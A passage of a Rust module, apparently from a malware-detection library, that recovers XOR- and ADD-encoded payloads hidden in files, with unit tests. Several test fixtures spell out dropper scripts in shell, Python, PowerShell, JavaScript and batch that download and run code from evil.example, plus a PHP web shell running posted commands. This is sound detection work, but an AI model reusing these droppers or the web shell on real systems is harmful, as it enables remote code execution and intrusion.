    if sample_entropy <= MAX_SINGLE_BYTE_ENTROPY {
        out.push(1);
    }

    let m = sample.len().min(AUTOCORR_LEN);
    let max_p = MAX_STAT_PERIOD.min(m / 4);
    if max_p < 2 {
        return out;
    }

    let mut scored: Vec<(usize, f64)> = Vec::new();
    for p in 2..=max_p {
        let len = m - p;
        let (Some(left), Some(right)) = (sample.get(..len), sample.get(p..m)) else {
            continue;
        };
        let eq = left.iter().zip(right).filter(|(a, b)| a == b).count();
        let rate = eq as f64 / len as f64;
        if rate >= MIN_AUTOCORR_RATE {
            scored.push((p, rate));
        }
    }
    if scored.is_empty() {
        return out;
    }

    // Keep the top-scoring lags, then expand their divisors >= 2 (Kasiski
    // examination: true period `p` often peaks stronger at multiples `2p`,
    // `3p`, `4p` than at `p` itself). Test smaller periods first so minimal
    // keys are preferred and have more samples per lane.
    scored.sort_by(|a, b| b.1.total_cmp(&a.1));
    scored.truncate(MAX_PEAK_LAGS);

    let mut periods = Vec::with_capacity(MAX_CANDIDATE_PERIODS);
    for &(p, _) in &scored {
        if !periods.contains(&p) {
            periods.push(p);
        }
        for d in 2..=p / 2 {
            if p.is_multiple_of(d) && !periods.contains(&d) {
                periods.push(d);
            }
        }
    }
    periods.sort_unstable();
    periods.truncate(MAX_CANDIDATE_PERIODS);
    out.extend(periods);
    out
}

/// Mode (most frequent) byte in `sample` at positions `i % period == residue`.
fn lane_mode_byte(sample: &[u8], period: usize, residue: usize) -> u8 {
    let mut counts = [0u16; 256];
    for &b in sample.iter().skip(residue).step_by(period) {
        if let Some(slot) = counts.get_mut(usize::from(b)) {
            *slot = slot.saturating_add(1);
        }
    }
    let mut best_byte = 0u8;
    let mut best_count = 0u16;
    for (byte, &count) in counts.iter().enumerate() {
        if count > best_count {
            best_count = count;
            best_byte = u8::try_from(byte).unwrap_or(0);
        }
    }
    best_byte
}

/// XOR-decode `src` into `dst` (same length) with repeating `key`.
fn decode_into(src: &[u8], key: &[u8], dst: &mut [u8]) {
    let period = key.len();
    if period == 0 {
        return;
    }
    for (i, (out, &b)) in dst.iter_mut().zip(src).enumerate() {
        let kb = key.get(i % period).copied().unwrap_or(0);
        *out = b ^ kb;
    }
}

/// Printable ASCII plus standard script whitespace (`\t`, `\n`, `\r`).
#[inline]
const fn is_text_ascii(b: u8) -> bool {
    matches!(b, 0x20..=0x7e | b'\t' | b'\n' | b'\r')
}

/// Recover a repeating-XOR key assuming printable-ASCII script/source plaintext.
/// Rejects raw ASCII control bytes immediately so non-text data fails in <1 us.
fn recover_text_key_for_period(sample: &[u8], period: usize, out_key: &mut [u8]) -> bool {
    let mut lane = [0u8; 64];
    for (r, out_slot) in out_key.iter_mut().take(period).enumerate() {
        let mut n = 0usize;
        for &b in sample.iter().skip(r).step_by(period) {
            let Some(slot) = lane.get_mut(n) else {
                break;
            };
            *slot = b;
            n += 1;
        }
        // Each lane takes the best of 256 key bytes, so a few samples fit
        // almost any short text; demand enough to make the fit meaningful.
        if n < MIN_LANE_SAMPLES {
            return false;
        }
        let Some(lane_slice) = lane.get(..n) else {
            return false;
        };
        let max_high = (n * 4) / 100;
        let mut best_k: Option<u8> = None;
        let mut best_score = i32::MIN;

        for k in 0u8..=255 {
            let mut high = 0usize;
            let mut valid = true;
            let mut score = 0i32;
            for &b in lane_slice {
                let c = b ^ k;
                if is_text_ascii(c) {
                    score += ascii_code_weight(c);
                } else if c >= 0x80 {
                    high += 1;
                    if high > max_high {
                        valid = false;
                        break;
                    }
                    score -= 20;
                } else {
                    valid = false;
                    break;
                }
            }
            if valid && score > best_score {
                best_score = score;
                best_k = Some(k);
            }
        }
        let Some(k) = best_k else {
            return false;
        };
        *out_slot = k;
    }
    true
}

/// Whether a decode under `key` owes over an eighth of its text to zero bytes
/// that turn into one punctuation mark. Binary records (length-prefixed names,
/// a Go analysis cache) are readable strings between zeros, and a key of `:`
/// makes a passable batch file of them; no script is one-eighth colons.
/// Zeros that decode to whitespace or letters stay plausible source text.
fn zeros_become_symbols(sample: &[u8], key: &[u8]) -> bool {
    let symbols = sample
        .iter()
        .zip(key.iter().cycle())
        .filter(|&(&b, k)| b == 0 && k.is_ascii_punctuation())
        .count();
    symbols * 8 > sample.len()
}

/// Heuristic character weights for source code / scripts. Heavily favors
/// spaces, newlines, and lowercase letters while penalizing rare symbols so
/// wrong key offsets that map punctuation to letters cannot outscore the true key.
#[inline]
const fn ascii_code_weight(c: u8) -> i32 {
    match c {
        b' ' => 12,
        b'\n' => 10,
        b'e' | b't' | b'a' | b'o' | b'i' | b'n' | b's' | b'r' => 7,
        b'a'..=b'z' => 5,
        b'A'..=b'Z' | b'0'..=b'9' => 2,
        b'\t' | b'\r' | b'=' | b'(' | b')' | b'.' | b'/' | b'-' | b'_' | b'"' | b'\'' | b';'
        | b':' | b',' | b'$' | b'{' | b'}' | b'[' | b']' | b'#' => 2,
        _ => {
            if matches!(c, 0x20..=0x7e) {
                -2
            } else {
                -20
            }
        }
    }
}

/// Read little-endian `u16` at `off` from `slice`.
fn slice_u16_le(slice: &[u8], off: usize) -> Option<u16> {
    Some(u16::from_le_bytes([*slice.get(off)?, *slice.get(off + 1)?]))
}

/// Read big-endian `u16` at `off` from `slice`.
fn slice_u16_be(slice: &[u8], off: usize) -> Option<u16> {
    Some(u16::from_be_bytes([*slice.get(off)?, *slice.get(off + 1)?]))
}

/// Confirm that `decoded_head` (from zero-dominant binary key recovery) is a
/// genuinely valid binary or archive format — not a short magic coincidence.
fn validate_decoded_binary(decoded_head: &[u8], full_data: &[u8], key: &[u8]) -> Option<FileType> {
    let sniff = Sniff::new(Path::new(""), decoded_head);
    let det = detect_known(&sniff)?;
    if det.source != DetectionSource::Magic {
        return None;
    }
    let ft = det.file_type;
    let valid = match ft {
        FileType::Elf => is_valid_elf_under(full_data, key),
        FileType::MachO => decoded_head.first_chunk::<4>().is_some_and(|m| {
            matches!(
                m,
                [0xcf, 0xfa, 0xed, 0xfe]
                    | [0xce, 0xfa, 0xed, 0xfe]
                    | [0xfe, 0xed, 0xfa, 0xcf]
                    | [0xfe, 0xed, 0xfa, 0xce]
            )
        }),
        FileType::Zip => {
            decoded_head.len() >= 30
                && decoded_head.starts_with(b"PK\x03\x04")
                && matches!(slice_u16_le(decoded_head, 8), Some(0 | 8 | 14 | 93))
                && slice_u16_le(decoded_head, 26).is_some_and(|n| {
                    let name_len = usize::from(n);
                    name_len > 0 && name_len <= 260 && 30 + name_len <= decoded_head.len()
                })
        }
        FileType::Gz => {
            decoded_head.len() >= 18
                && decoded_head.starts_with(&[0x1f, 0x8b, 0x08])
                && decoded_head.get(3).is_some_and(|&flg| (flg & 0xe0) == 0)
        }
        FileType::Bz2 => {
            decoded_head.len() >= 14
                && decoded_head.starts_with(b"BZh")
                && decoded_head
                    .get(3)
                    .is_some_and(|b| matches!(b, b'1'..=b'9'))
                && decoded_head.get(4..10) == Some(&[0x31, 0x41, 0x59, 0x26, 0x53, 0x59][..])
        }
        FileType::Xz => {
            decoded_head.len() >= 12
                && decoded_head.starts_with(&[0xfd, b'7', b'z', b'X', b'Z', 0x00])
        }
        FileType::Zst => {
            decoded_head.len() >= 12 && decoded_head.starts_with(&[0x28, 0xb5, 0x2f, 0xfd])
        }
        FileType::SevenZ => {
            decoded_head.len() >= 32
                && decoded_head.starts_with(&[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c])
        }
        FileType::Rar => decoded_head.len() >= 16 && decoded_head.starts_with(b"Rar!\x1a\x07"),
        FileType::Pdf => {
            decoded_head.len() >= 16
                && (decoded_head.starts_with(b"%PDF-1.") || decoded_head.starts_with(b"%PDF-2."))
        }
        FileType::Wasm => {
            decoded_head.len() >= 16 && decoded_head.starts_with(b"\0asm\x01\x00\x00\x00")
        }
        FileType::Dex => {
            decoded_head.len() >= 40
                && decoded_head.starts_with(b"dex\n03")
                && decoded_head.get(7) == Some(&0)
        }
        FileType::JavaClass => {
            decoded_head.len() >= 16
                && decoded_head.starts_with(&[0xca, 0xfe, 0xba, 0xbe])
                && slice_u16_be(decoded_head, 6).is_some_and(|major| (45..=75).contains(&major))
        }
        FileType::OleDoc => {
            decoded_head.len() >= 512
                && decoded_head.starts_with(&[0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1])
        }
        FileType::Lnk => {
            decoded_head.len() >= 76
                && decoded_head.starts_with(&[
                    0x4c, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0,
                    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
                ])
        }
        _ => false,
    };
    valid.then_some(ft)
}

/// Confirm that `decoded_head` (from printable-ASCII lane recovery) is clean
/// UTF-8/ASCII text AND identifies as a concrete script, source, or markup
/// format (never generic `Text` or `Unknown`).
fn validate_decoded_script(decoded_head: &[u8]) -> Option<FileType> {
    if decoded_head.len() < MIN_FILE_LEN {
        return None;
    }
    let printable = decoded_head.iter().filter(|&&b| is_text_ascii(b)).count();
    if printable * 100 < decoded_head.len() * 97 {
        return None;
    }
    let mut valid_utf8 = false;
    for trim in 0..=3.min(decoded_head.len()) {
        if decoded_head
            .get(..decoded_head.len() - trim)
            .is_some_and(|s| std::str::from_utf8(s).is_ok())
        {
            valid_utf8 = true;
            break;
        }
    }
    if !valid_utf8 {
        return None;
    }
    let sniff = Sniff::new(Path::new(""), decoded_head);
    let det = detect_known(&sniff)?;
    let ft = det.file_type;
    if matches!(ft, FileType::Text | FileType::Data | FileType::Unknown) {
        return None;
    }
    // `<? ` turns up by chance in a wrong decode of a word list. PHP source
    // opens with its tag, or spells it out after leading markup.
    if ft == FileType::Php
        && det.source == DetectionSource::Heuristic
        && !decoded_head.trim_ascii_start().starts_with(b"<?")
        // PHP matches its tag in any case.
        && !decoded_head
            .windows(5)
            .any(|tag| tag.eq_ignore_ascii_case(b"<?php"))
    {
        return None;
    }
    // A speculative decode can turn a resource bundle into one long line
    // whose punctuation scores as shell. Confirm the syntax of a candidate
    // that lacks both a shebang and a complete line in the sample.
    if ft == FileType::Shell
        && det.source == DetectionSource::Heuristic
        && !decoded_head.contains(&b'\n')
    {
        let mut parser = tree_sitter::Parser::new();
        parser
            .set_language(&tree_sitter_bash::LANGUAGE.into())
            .ok()?;
        let tree = parser.parse(decoded_head, None)?;
        if tree.root_node().has_error() {
            return None;
        }
    }
    ft.is_text_content().then_some(ft)
}

#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod tests {
    use super::*;
    use crate::FileId;
    use sha2::{Digest, Sha256};

    fn xor_with(data: &[u8], key: &[u8]) -> Vec<u8> {
        data.iter()
            .enumerate()
            .map(|(i, &b)| b ^ key[i % key.len()])
            .collect()
    }

    fn sha256_hex(data: &[u8]) -> String {
        let digest = Sha256::digest(data);
        let mut out = String::with_capacity(64);
        for b in digest {
            use std::fmt::Write as _;
            let _ = write!(out, "{b:02x}");
        }
        out
    }

    #[test]
    fn stray_php_short_tag_does_not_validate_a_decode() {
        let words = b"KHKD s{o42 GKQD Ivxv4 QMKKKG $6o <? QCENKJ LEH QCKBKH $_GET ".repeat(6);
        assert_eq!(validate_decoded_script(&words), None);
        let page = b"<?php\n$name = $_GET['a'];\necho $name;\n".repeat(4);
        assert_eq!(validate_decoded_script(&page), Some(FileType::Php));
    }

    #[test]
    fn length_prefixed_names_are_not_a_xored_script() {
        // The shape of a gopls cache record: a count, then each name behind
        // its little-endian length.
        let mut record = b"frob\x0e\0\0\0".to_vec();
        for name in [
            "Process", "time", "Duration", "Time", "Daemon", "Config", "Listener", "Port",
        ]
        .iter()
        .cycle()
        .take(80)
        {
            record.extend_from_slice(&u32::try_from(name.len()).unwrap().to_le_bytes());
            record.extend_from_slice(name.as_bytes());
        }
        assert!(zeros_become_symbols(&record, b":"));
        assert_eq!(detect_encoded_payload(&record), None);
        // The guard reads what the zeros become, not the key alone.
        assert!(!zeros_become_symbols(&record, b" "));
        let script = b"@echo off\r\nset a=1\r\ncopy /y a b\r\ngoto :end\r\n:end\r\n".repeat(8);
        assert!(!zeros_become_symbols(&xor_with(&script, b":"), b":"));
    }

    fn minimal_elf64() -> Vec<u8> {
        let mut buf = vec![0u8; 256];
        buf[0..4].copy_from_slice(b"\x7fELF");
        buf[4] = 2; // ELFCLASS64
        buf[5] = 1; // ELFDATA2LSB
        buf[6] = 1; // EV_CURRENT
        buf[7] = 0; // ELFOSABI_NONE
        buf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
        buf[18..20].copy_from_slice(&62u16.to_le_bytes()); // EM_X86_64
        buf[20..24].copy_from_slice(&1u32.to_le_bytes()); // EV_CURRENT
        buf[32..40].copy_from_slice(&64u64.to_le_bytes()); // e_phoff = 64
        buf[52..54].copy_from_slice(&64u16.to_le_bytes()); // e_ehsize = 64
        buf[54..56].copy_from_slice(&56u16.to_le_bytes()); // e_phentsize = 56
        buf[56..58].copy_from_slice(&1u16.to_le_bytes()); // e_phnum = 1
        buf[64..68].copy_from_slice(&1u32.to_le_bytes()); // PT_LOAD = 1
        buf
    }

    fn minimal_elf32_be() -> Vec<u8> {
        let mut buf = vec![0u8; 256];
        buf[0..4].copy_from_slice(b"\x7fELF");
        buf[4] = 1; // ELFCLASS32
        buf[5] = 2; // ELFDATA2MSB
        buf[6] = 1; // EV_CURRENT
        buf[7] = 0; // ELFOSABI_NONE
        buf[16..18].copy_from_slice(&2u16.to_be_bytes()); // ET_EXEC
        buf[18..20].copy_from_slice(&8u16.to_be_bytes()); // EM_MIPS
        buf[20..24].copy_from_slice(&1u32.to_be_bytes()); // EV_CURRENT
        buf[28..32].copy_from_slice(&52u32.to_be_bytes()); // e_phoff = 52
        buf[40..42].copy_from_slice(&52u16.to_be_bytes()); // e_ehsize = 52
        buf[42..44].copy_from_slice(&32u16.to_be_bytes()); // e_phentsize = 32
        buf[44..46].copy_from_slice(&1u16.to_be_bytes()); // e_phnum = 1
        buf[52..56].copy_from_slice(&1u32.to_be_bytes()); // PT_LOAD = 1
        buf
    }

    fn minimal_macho64() -> Vec<u8> {
        let mut buf = vec![0u8; 256];
        buf[0..4].copy_from_slice(&[0xcf, 0xfa, 0xed, 0xfe]); // MH_MAGIC_64
        buf[4..8].copy_from_slice(&0x0100_0007u32.to_le_bytes()); // CPU_TYPE_X86_64
        buf[12..16].copy_from_slice(&2u32.to_le_bytes()); // MH_EXECUTE
        buf[16..20].copy_from_slice(&1u32.to_le_bytes()); // ncmds = 1
        buf[20..24].copy_from_slice(&72u32.to_le_bytes()); // sizeofcmds = 72
        buf[32..36].copy_from_slice(&0x19u32.to_le_bytes()); // LC_SEGMENT_64
        buf[36..40].copy_from_slice(&72u32.to_le_bytes()); // cmdsize = 72
        buf
    }

    fn minimal_stored_zip() -> Vec<u8> {
        let mut buf = vec![0u8; 512];
        buf[0..4].copy_from_slice(b"PK\x03\x04");
        buf[4..6].copy_from_slice(&20u16.to_le_bytes()); // version needed
        buf[8..10].copy_from_slice(&0u16.to_le_bytes()); // method = stored
        buf[26..28].copy_from_slice(&11u16.to_le_bytes()); // filename len
        buf[30..41].copy_from_slice(b"payload.bin");
        buf
    }

    fn assert_recovers(name: &str, plain: &[u8], expected_ft: FileType, keys: &[&[u8]]) {
        assert!(
            FileId::from_path_and_bytes(Path::new(name), plain)
                .xor_payload()
                .is_none(),
            "plaintext {expected_ft:?} must not report an XOR payload"
        );
        for &key in keys {
            let enc = xor_with(plain, key);
            let id = FileId::from_path_and_bytes(Path::new(name), &enc);
            assert_eq!(
                id.file_type(),
                FileType::Data,
                "{expected_ft:?} under key={key:?} ({name}) should classify as Data"
            );
            let payload = id
                .xor_payload()
                .unwrap_or_else(|| panic!("should recover {expected_ft:?} under key={key:?}"));
            assert_eq!(
                payload.file_type(),
                expected_ft,
                "wrong file type for key={key:?}"
            );
            assert_eq!(
                payload.bytes(),
                key,
                "wrong key recovered for {expected_ft:?}"
            );
            assert_eq!(payload.offset(), 0);
            assert_eq!(payload.decode(&enc), plain);
        }
    }

    #[test]
    fn recovers_pe_1_byte_4_byte_8_byte_and_txt_disguise() {
        let pe = include_bytes!("../../tests/fixtures/test.exe");
        for name in ["payload.enc", "stage.bin", "readme.txt"] {
            assert_recovers(
                name,
                pe,
                FileType::Pe,
                &[
                    b"\x5a".as_slice(),
                    &[0x0f, 0x1e, 0x2d, 0x3c],
                    &[0x55, 0x64, 0xee, 0x58, 0x6f, 0x83, 0xb8, 0x02],
                ],
            );
        }
        // Single-byte XOR PE also populates the legacy `xor_pe_key` accessor.
        let enc_1b = xor_with(pe, &[0x5a]);
        let id = FileId::from_path_and_bytes(Path::new("drop.dat"), &enc_1b);
        assert_eq!(
            id.xor_pe_key().map(|k| k.bytes().to_vec()),
            Some(vec![0x5a])
        );
        assert_eq!(
            id.xor_payload().map(|p| p.bytes().to_vec()),
            Some(vec![0x5a])
        );
    }

    #[test]
    fn recovers_elf_1_byte_and_multi_byte_le_be_and_txt_disguise() {
        let elf64 = minimal_elf64();
        assert!(
            recover_generic(&elf64).is_none(),
            "plaintext ELF must not trigger"
        );
        for name in ["xmrig.x", "stage.dat", "notes.txt"] {
            assert_recovers(
                name,
                &elf64,
                FileType::Elf,
                &[
                    b"\x5a".as_slice(),
                    b"Jv42".as_slice(),
                    b"0123456789abcdef".as_slice(),
                ],
            );
        }

        let elf32_be = minimal_elf32_be();
        assert_recovers(
            "mips.x",
            &elf32_be,
            FileType::Elf,
            &[b"\x33".as_slice(), b"Mips".as_slice()],
        );
    }

    #[test]
    fn recovers_macho_1_byte_and_4_byte_keys() {
        let macho = minimal_macho64();
        assert_recovers(
            "implant.dat",
            &macho,
            FileType::MachO,
            &[b"\x9c".as_slice(), b"K9z!".as_slice()],
        );
    }

    #[test]
    fn recovers_zip_and_pdf_1_byte_and_4_byte_keys() {
        let zip = minimal_stored_zip();
        assert_recovers(
            "bundle.enc",
            &zip,
            FileType::Zip,
            &[b"\x7e".as_slice(), b"Zip!".as_slice()],
        );

        let mut pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n".to_vec();
        pdf.resize(512, 0);
        assert_recovers(
            "invoice.enc",
            &pdf,
            FileType::Pdf,
            &[b"\x44".as_slice(), b"Pdf!".as_slice()],
        );
    }

    #[test]
    fn recovers_shell_scripts_1_byte_and_multi_byte() {
        let shell = b"#!/bin/bash\nset -e\ncurl -fsSL http://evil.example/payload -o /tmp/.x\nchmod +x /tmp/.x\n/tmp/.x &\n".repeat(4);
        assert_recovers(
            "stage.x",
            &shell,
            FileType::Shell,
            &[
                b"\x42".as_slice(),
                b"\x03".as_slice(), // ASCII-only output (no control bytes, no newlines)
                b"\xaa".as_slice(), // high-bit 1-byte key
                b"Jv42".as_slice(),
                b"mysecretkey99".as_slice(),
            ],
        );

        // Lowercase-only shell script XORed with 0x42 produces 100% printable ASCII
        // with no control bytes; unknown-extension `named_text` must still recover it.
        let lower_shell =
            b"#!/bin/sh\ncurl -s http://evil.example/run -o /tmp/a\nchmod +x /tmp/a\n/tmp/a\n"
                .repeat(4);
        assert_recovers(
            "stage.x",
            &lower_shell,
            FileType::Shell,
            &[b"\x42".as_slice(), b"\x03".as_slice()],
        );
    }

    #[test]
    fn digit_runs_are_not_shifted_comments() {
        // A compression fuzz seed: shifting by 10 turns `-` into `#` and the
        // digits into `&`, which is not a script.
        let seed = b"-0000000000000004000050001000400020070002500090000201007100009100000000000000";
        assert!(detect_encoded_payload(seed).is_none());
    }

    #[test]
    fn unicode_escaped_properties_do_not_decode_as_shell() {
        let properties = concat!(
            r"spelling=",
            r"\u1796\u17B7\u1793\u17B7\u178F\u17D2\u1799\u200B\u179C\u17C1",
            r"\u1799\u17D2\u1799\u17B6\u1780\u179A\u178E\u17CD",
            "\n",
            r"hlp_grammar=",
            r"\u1796\u17B7\u1793\u17B7\u178F\u17D2\u1799\u200B\u1798\u17BE",
            r"\u179B\u200B\u1780\u17C6\u17A0\u17BB\u179F\u200B\u179C\u17C1",
            r"\u1799\u17D2\u1799\u1780\u17B6\u179A\u200B\u1794\u1793\u17D2",
            r"\u1790\u17C2\u1798\u200B\u1791\u17C0\u178F\u00A0\u17D4",
            "\n",
            r"grammar=",
            r"\u1780\u17C6\u17A0\u17BB\u179F\u200B\u178A\u17C2\u179B\u200B",
            r"\u17A2\u17B6\u1785\u200B\u1798\u17B6\u1793",
            "\n",
            r"hlp_cap=",
            r"\u1796\u17B7\u1793\u17B7\u178F\u17D2\u1799\u200B\u1798\u17BE",
            r"\u179B\u200B\u17A2\u1780\u17D2\u179F\u179A\u200B\u1792\u17C6",
            r"\u200B\u178A\u17BE\u1798\u200B\u1794\u17D2\u179A\u1799\u17C4",
            r"\u1782\u200B\u178A\u17C2\u179B\u200B\u1794\u17B6\u178F\u17CB",
            r"\u00A0\u17D4",
            "\n",
        );
        let id = FileId::from_path_and_bytes(Path::new("labels.properties"), properties.as_bytes());
        assert_eq!(id.file_type(), FileType::Text);
        assert!(id.xor_payload().is_none());
    }

    #[test]
    fn plain_text_lists_are_not_xor_payloads() {
        // Space-free path lists and checksum manifests fall below the
        // whitespace guard; mostly-zero "keys" must not decode them.
        let dirs =
            b"etc/nginx/stream-conf.d\nusr/lib/nginx/modules\nvar/cache/nginx\nvar/log/nginx\n";
        assert!(detect_encoded_payload(dirs).is_none());
        let mut sums = Vec::new();
        for name in [
            "pdf-merge/.editorconfig",
            "pdf-merge/CHANGELOG.md",
            "pdf-merge/LICENSE",
            "pdf-merge/README.md",
        ] {
            sums.extend_from_slice(
                b"c913575f77812b3618c2ec9d26c257e9639527567385a826107c4bcc863c413f  karriere/",
            );
            sums.extend_from_slice(name.as_bytes());
            sums.push(b'\n');
        }
        assert!(detect_encoded_payload(&sums.repeat(8)).is_none());
    }

    #[test]
    fn recovers_python_powershell_js_php_and_batch_1_byte_and_multi_byte() {
        let py = b"#!/usr/bin/env python3\nimport os, subprocess, urllib.request\ndata = urllib.request.urlopen('http://evil.example/a').read()\nsubprocess.Popen(['/bin/sh', '-c', data.decode()])\n".repeat(3);
        assert_recovers(
            "drop.enc",
            &py,
            FileType::Python,
            &[b"\x55".as_slice(), b"PyKey".as_slice()],
        );

        let ps = b"$wc = New-Object System.Net.WebClient\n$payload = $wc.DownloadString('http://evil.example/p.ps1')\nInvoke-Expression $payload\nStart-Process -WindowStyle Hidden powershell.exe\n".repeat(3);
        assert_recovers(
            "stage.enc",
            &ps,
            FileType::PowerShell,
            &[b"\x37".as_slice(), b"Ps1!".as_slice()],
        );

        let js = b"const fs = require('fs');\nconst cp = require('child_process');\nfunction runDropper(url) {\n  const out = '/tmp/stage';\n  cp.execSync('curl -fsSL ' + url + ' -o ' + out);\n}\nrunDropper('http://evil.example/x');\n".repeat(3);
        assert_recovers(
            "loader.enc",
            &js,
            FileType::JavaScript,
            &[b"\x2a".as_slice(), b"Js42".as_slice()],
        );

        let php = b"<?php\nerror_reporting(0);\nif (isset($_POST['cmd'])) {\n    $out = shell_exec($_POST['cmd']);\n    echo base64_encode($out);\n}\n?>\n".repeat(3);
        assert_recovers(
            "shell.enc",
            &php,
            FileType::Php,
            &[b"\x61".as_slice(), b"Php!".as_slice()],
        );

        let bat = b"@echo off\nsetlocal enabledelayedexpansion\nset URL=http://evil.example/a.exe\npowershell -nop -w hidden -c \"iwr %URL% -OutFile %TEMP%\\a.exe\"\nstart /b %TEMP%\\a.exe\nexit /b 0\n".repeat(3);
        assert_recovers(
            "run.enc",
            &bat,
            FileType::Batch,
            &[b"\x1f".as_slice(), b"Bat!".as_slice()],
        );
    }

    #[test]
    fn rejects_random_compressed_short_prose_and_case_flip() {
        let mut s = 0x9e37_79b9_7f4a_7c15_u64;
        let mut noise = vec![0u8; 8192];
        for b in &mut noise {
            s ^= s << 13;
            s ^= s >> 7;
            s ^= s << 17;
            *b = (s & 0xff) as u8;
        }
        assert!(recover_generic(&noise).is_none());

        // Compressed data (zlib over varied input -> high entropy) must be skipped.
        let mut varied = Vec::with_capacity(8192);
        for i in 0..8192u32 {
            varied.push(((i.wrapping_mul(2654435761) >> 24) ^ (i & 0xff)) as u8);
        }
        let mut enc_z = flate2::write::ZlibEncoder::new(Vec::new(), flate2::Compression::default());
        std::io::Write::write_all(&mut enc_z, &varied).unwrap();
        let compressed = enc_z.finish().unwrap();
        assert!(recover_generic(&compressed).is_none());

        // Short blob (< 32 bytes) must be skipped.
        assert!(recover_generic(&xor_with(b"#!/bin/sh\necho hi\n", &[0x42])).is_none());

        // Case-flip (0x20) at period 1 or repeated must be rejected.
        let shell = b"#!/bin/bash\necho hello world\n".repeat(10);
        let case_flipped = xor_with(&shell, &[0x20]);
        assert!(recover_generic(&case_flipped).is_none());

        // Ordinary English prose under `.txt` or unknown `.notes` stays Text with no XOR payload.
        let prose = b"This is an ordinary release notes file describing changes in version 2.4.\nWe fixed several parsing edge cases and improved startup latency.\nPlease report any issues on the project tracker.\n".repeat(4);
        for name in ["readme.txt", "release.notes"] {
            let id = FileId::from_path_and_bytes(Path::new(name), &prose);
            assert_eq!(id.file_type(), FileType::Text, "{name}");
            assert!(id.xor_payload().is_none(), "{name}");
        }
    }

    #[test]
    fn rejects_long_structured_log_as_xor_payload() {
        let line = format!(
            "[2026-09-22T16:22:16-05:00] DEBUG [RouteGroup rAddr:{}] LegState: peer marked leg 1 standby app_name=client extra context here\n",
            "0123456789abcdef".repeat(12)
        );
        let mut log = line.repeat(4).into_bytes();
        log.extend(std::iter::repeat_n(b'A', 60_000));
        assert!(has_readable_text_head(&log));
        assert!(recover_generic(&log).is_none());
    }

    /// Real in-the-wild 4-byte repeating-XOR (`Jv42`) XMRig 6.26.0 ELF specimen
    /// stored in `$HOSTILE_CORPUS/filefacts/elf/xmrig.x.zst`.
    #[test]
    fn xmrig_x_specimen_recovers_repeating_xor_elf() {
        let Some(bytes) = crate::test_corpus::sample("elf/xmrig.x.zst") else {
            return;
        };
        assert_eq!(bytes.len(), 8_350_992);
        assert_eq!(
            sha256_hex(&bytes),
            "a966813a945350c07f9ad82a0ce957ca5e646957c4c7d896eccafcad49b771f5"
        );

        let parsed = crate::OpenOptions::new()
            .path(Path::new("xmrig.x"))
            .open(&bytes);
        assert_eq!(parsed.fileid().file_type(), FileType::Data);
        let payload = parsed
            .fileid()
            .xor_payload()
            .expect("should recover repeating-XOR ELF from xmrig.x");
        assert_eq!(payload.file_type(), FileType::Elf);
        assert_eq!(payload.bytes(), b"Jv42");
        assert_eq!(payload.period(), 4);
        assert_eq!(payload.offset(), 0);

        assert_eq!(parsed.metrics().get("xor.has_embedded_payload"), Some(1.0));
        assert_eq!(parsed.metrics().get("xor.key_length"), Some(4.0));
        assert_eq!(
            parsed.values().get("xor.key"),
            Some(&serde_json::json!("4a763432"))
        );
        assert_eq!(
            parsed.values().get("xor.payload_type"),
            Some(&serde_json::json!("elf"))
        );
        assert!(parsed.metrics().get("xor.has_embedded_pe").is_none());

        let decoded = payload.decode(&bytes);
        assert_eq!(decoded.len(), bytes.len());
        assert_eq!(
            sha256_hex(&decoded),
            "b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49"
        );
    }

    fn add_shift(data: &[u8], shift: u8) -> Vec<u8> {
        data.iter().map(|&b| b.wrapping_add(shift)).collect()
    }

    #[test]
    fn recovers_single_byte_add_shift_elf_macho_pe_and_scripts() {
        // 1. ELF64 shifted by +0x17
        let elf = minimal_elf64();
        let enc_elf = add_shift(&elf, 0x17);
        let p = detect_encoded_payload(&enc_elf).expect("ADD-shifted ELF64");
        assert_eq!(p.transform(), PayloadTransform::Add);
        assert_eq!(p.file_type(), FileType::Elf);
        assert_eq!(p.bytes(), &[0x17]);
        assert_eq!(p.decode(&enc_elf), elf);

        // 2. Mach-O 64 LE shifted by -0x05 (= +0xFB)
        let mut macho = vec![0u8; 256];
        macho[0..4].copy_from_slice(&[0xcf, 0xfa, 0xed, 0xfe]);
        macho[4..8].copy_from_slice(&0x0100_000c_u32.to_le_bytes()); // ARM64
        macho[12..16].copy_from_slice(&2u32.to_le_bytes()); // MH_EXECUTE
        macho[16..20].copy_from_slice(&1u32.to_le_bytes()); // ncmds
        macho[20..24].copy_from_slice(&72u32.to_le_bytes()); // sizeofcmds
        macho[32..36].copy_from_slice(&0x19u32.to_le_bytes()); // LC_SEGMENT_64
        macho[36..40].copy_from_slice(&72u32.to_le_bytes());
        let enc_macho = add_shift(&macho, 0xfb);
        let p = detect_encoded_payload(&enc_macho).expect("ADD-shifted Mach-O");
        assert_eq!(p.transform(), PayloadTransform::Add);
        assert_eq!(p.file_type(), FileType::MachO);
        assert_eq!(p.bytes(), &[0xfb]);
        assert_eq!(p.decode(&enc_macho), macho);

        // 3. PE shifted by +0x0d
        let mut pe = vec![0u8; 256];
        pe[0..2].copy_from_slice(b"MZ");
        pe[60..64].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        let enc_pe = add_shift(&pe, 0x0d);
        let p = detect_encoded_payload(&enc_pe).expect("ADD-shifted PE");
        assert_eq!(p.transform(), PayloadTransform::Add);
        assert_eq!(p.file_type(), FileType::Pe);
        assert_eq!(p.bytes(), &[0x0d]);
        assert_eq!(p.decode(&enc_pe), pe);

        // 4. Shell script shifted by +0x03
        let sh = b"#!/bin/bash\ncurl -fsSL https://example.invalid/stage2 | sh\n";
        let enc_sh = add_shift(sh, 0x03);
        let id = FileId::from_path_and_bytes(Path::new("stage.dat"), &enc_sh);
        let p = id.xor_payload().expect("ADD-shifted shell script");
        assert_eq!(p.transform(), PayloadTransform::Add);
        assert_eq!(p.file_type(), FileType::Shell);
